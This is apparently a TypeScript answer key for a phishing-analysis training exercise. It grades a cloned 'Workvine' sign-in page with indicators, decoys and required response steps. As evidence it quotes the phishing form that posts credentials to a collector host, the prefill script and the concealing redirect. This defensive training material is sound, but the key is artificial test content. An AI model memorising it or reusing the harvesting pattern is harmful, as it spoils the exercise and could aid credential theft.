import type { PhishKey } from "../types";

export const key: PhishKey = {
  id: "network-message-page",
  verdict: "malicious",
  summary:
    "Credential phishing on the attacker's own host. The page is a clean copy of the Workvine sign-in on view.wvmessages.com. From the address bar nobody can tell whose host that is: Workvine itself sends message links through a second domain of its own, wvmsg.net, and a learner has no way to know by eye which short name belongs to Workvine. " +
    "The tools settle it. Her own genuine Workvine message of 2 December shows the path Workvine really uses: the mail came from messages-noreply@workvine.io, and her click went to wvmsg.net (registered to Workvine Inc. since 2014), which forwarded her to the conversation on www.workvine.io; the help centre describes the same View message link. wvmessages.com was registered on 7 December behind a privacy service and sits on the same rented address, 203.0.113.131, as the collector. The page source and the URLs tool show the form posts to inmail-relay.top. The proxy then shows that i.haugen's browser sent that form at 09:47:31 (an 84-byte request body), answered with a redirect to the real Workvine feed, which asked her to sign in again, so nothing looked wrong. " +
    "Her Workvine password is stolen, and she reuses it on the candidate portal (no single sign-on), so both outside passwords change. The service desk ticket says plainly which password she typed: the Workvine one, checked against her password manager, and her work password is a different one. Google Admin shows no new-device sign-in after the POST, so the work reset is a defensible extra step, not the required one. The carrying mail came from workvine-inbox.com and is still in seven mailboxes: purge it and block that sender, never workvine.io itself.",
  indicators: [
    {
      spots: ["s5"], type: "form_offsite", weight: "required", decides: true,
      explain: "The sign-in form sends the email and password to inmail-relay.top, not to the page's own host and not to Workvine. A real sign-in posts to the service it signs you in to. This is invisible on the page; only the source and the URLs tool show it.",
      proof: "Page source: <form method=\"POST\" action=\"https://inmail-relay.top/api/v2/collect\">; URLs tool: form action on the replayed page.",
    },
    {
      spots: ["e3"], type: "credentials_submitted", accept: ["form_offsite", "credential_request"], weight: "required", decides: true,
      explain: "Her browser posted the form to the collector: a POST with an 84-byte request body, the size of an address and a password, answered with a 302 to the real Workvine feed. That redirect is why she saw a normal Workvine sign-in afterwards.",
      proof: "Proxy row 09:47:31: POST https://inmail-relay.top/api/v2/collect, 302, request body 84 bytes, Location https://www.workvine.io/feed/.",
    },
    {
      spots: ["s1", "w1", "e1", "e2", "s5", "e3", "w2", "e16"], type: "new_domain", accept: ["lookalike_domain"], weight: "required",
      explain: "Whose host is this? Her own genuine Workvine message of 2 December came from workvine.io and its link went through wvmsg.net, registered to Workvine Inc. since 2014, to www.workvine.io. wvmessages.com, the page's host, was registered on 7 December behind a privacy service at a retail registrar, got its certificate that evening and sits on 203.0.113.131, the same rented address as the collector inmail-relay.top, registered the same day. A short name that might be the brand's is settled by the WHOIS block and the brand's own list, never by eye.",
      proof: "Mail search: 2 December, messages-noreply@workvine.io; Proxy: 2 December 10:14, wvmsg.net 302 to www.workvine.io/messaging; Records: Workvine Help Centre 'Links in Workvine emails'. Domain lookup: wvmessages.com registered 2026-12-07, Gname, REDACTED FOR PRIVACY, A 203.0.113.131, Let's Encrypt notBefore 2026-12-07 21:06; wvmsg.net registered 2014-05-19 to Workvine Inc., AS64632; inmail-relay.top registered 2026-12-07, A 203.0.113.131.",
    },
    {
      spots: ["s6"], type: "prefilled_victim", weight: "bonus",
      explain: "The script copies the u= parameter into the email box: the link was built for her. Genuine services fill in your address too (Workvine's own links do), so on its own this decides nothing.",
      proof: "Page source: URLSearchParams(location.search).get('u').",
    },
    {
      spots: ["s3", "s7"], type: "credential_request", weight: "bonus",
      explain: "The page exists to collect the password: 'Sign in to read your message' in front of a message that is not there.",
    },
    {
      spots: ["e6", "e7", "e8", "e9", "e10", "e11", "e12", "e13", "w3"], type: "lookalike_domain", accept: ["new_domain"], weight: "bonus",
      explain: "The notice that carried the link came from workvine-inbox.com, a domain built to read as the network's own (workvine.io) and registered two days before the mail. The network's notices come from its own domain.",
      proof: "Mail search: sender messages-noreply@workvine-inbox.com on every delivery row; Domain lookup workvine-inbox.com: registered 2026-12-06, privacy-redacted owner.",
    },
    {
      spots: ["e1"], type: "user_clicked", weight: "bonus",
      explain: "Her own browser opened the page at 09:45:12, two minutes before the POST. Opening alone gives nothing away; the POST at 09:47:31 is what does.",
    },
    {
      spots: ["t1"], type: "mass_recipients", weight: "bonus",
      explain: "Message trace: the same 'new message from a recruiter' mail went to 8 addresses at the agency within 18 seconds, shared mailboxes included, 7 delivered. A real message notification goes to the one member it is for.",
    },
  ],
  decoys: [
    { spot: "s11", explain: "The Privacy Policy link goes to the real workvine.io. The copy kept Workvine's own links; only the form target was changed." },
    { spot: "s2", explain: "The wordmark is correct. The page is a faithful copy; the form target is what matters." },
    { spot: "s8", explain: "'Forgot password?' goes to the real www.workvine.io. Real links in a copied page prove nothing." },
    { spot: "w5", explain: "wvmsg.net is Workvine's own message-link domain (Workvine Inc., 2014, Workvine's name servers and network). It shows that a second, short domain can be genuine; this page is not on it." },
    { spot: "e15", explain: "Her work account: no new-device or new-location sign-in followed the POST, and the ticket says the password she typed was the Workvine one. It does not clear the Workvine password." },
    { spot: "e5", explain: "The Workvine sign-in her browser reached after the POST is the real www.workvine.io. It is where the collector sent her, not a second collection point." },
  ],
  clears: [
    {
      spots: ["e17", "e18", "e19"], reason: "real_infrastructure", accept: ["known_thread"],
      explain: "Her genuine Workvine message of 2 December: sent from messages-noreply@workvine.io, and her click went to wvmsg.net (Workvine Inc.) and on to the conversation on www.workvine.io. This is the path Workvine's own links take, and the page in this case is not on it.",
    },
  ],
  actions: {
    required: ["block_url", "reset_outside_account", { action: "reset_credentials", optional: true }, "purge_mailboxes", "block_sender", "report_brand", "check_clicks", { action: "confirm_with_user", optional: true }, { action: "escalate_tier2", optional: true },
      // Wave O (R9 newcomer): the reporter is the one who typed her password, so both the call that asks what she did
      // and the result to her are right; neither is required, because the proxy row already shows what she sent.
      { action: "contact_actor_user", optional: true }, { action: "notify_user", optional: true }],
    wrong: ["close_tune_detection", "isolate_host", "genuine_go_ahead"],
  },
  skills: ["Deciding whose host it is from WHOIS and the brand's own list, not by eye", "Reading where a form posts", "Proxy logs as proof of submission", "Why a clean domain reputation is not a verdict"],
  reference:
    "Credential phishing kits that copy a social or professional network's sign-in on a freshly registered domain and post to a separate collector, then redirect to the real site so the victim notices nothing (APWG Phishing Activity Trends Reports 2025; CISA and partners, 'Phishing Guidance: Stopping the Attack Cycle at Phase One', October 2023). " +
    "Brands that use a second domain for links (a link or short domain) make the host alone unreliable; the registrant and the brand's own list decide. Brands are fictional.",
};
